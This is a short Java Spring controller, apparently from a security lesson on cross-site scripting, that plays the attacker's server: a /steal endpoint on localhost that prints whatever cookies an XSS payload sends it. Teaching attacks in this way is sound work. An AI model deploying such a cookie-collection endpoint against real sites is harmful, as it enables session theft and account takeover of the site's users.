package com.claudelessons.security.attacks.xss;

import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

/**
 * Pretend this lives on the ATTACKER's server (in the video it's http://localhost:8080/steal).
 * The XSS payload sends the victim's cookies here. Watch the console.
 */
@RestController
public class StealController {

    @GetMapping("/steal")
    public String steal(@RequestParam(defaultValue = "") String cookie) {
        System.out.println("[XSS] >>> Attacker received cookies: " + cookie);
        return "ok";
    }
}
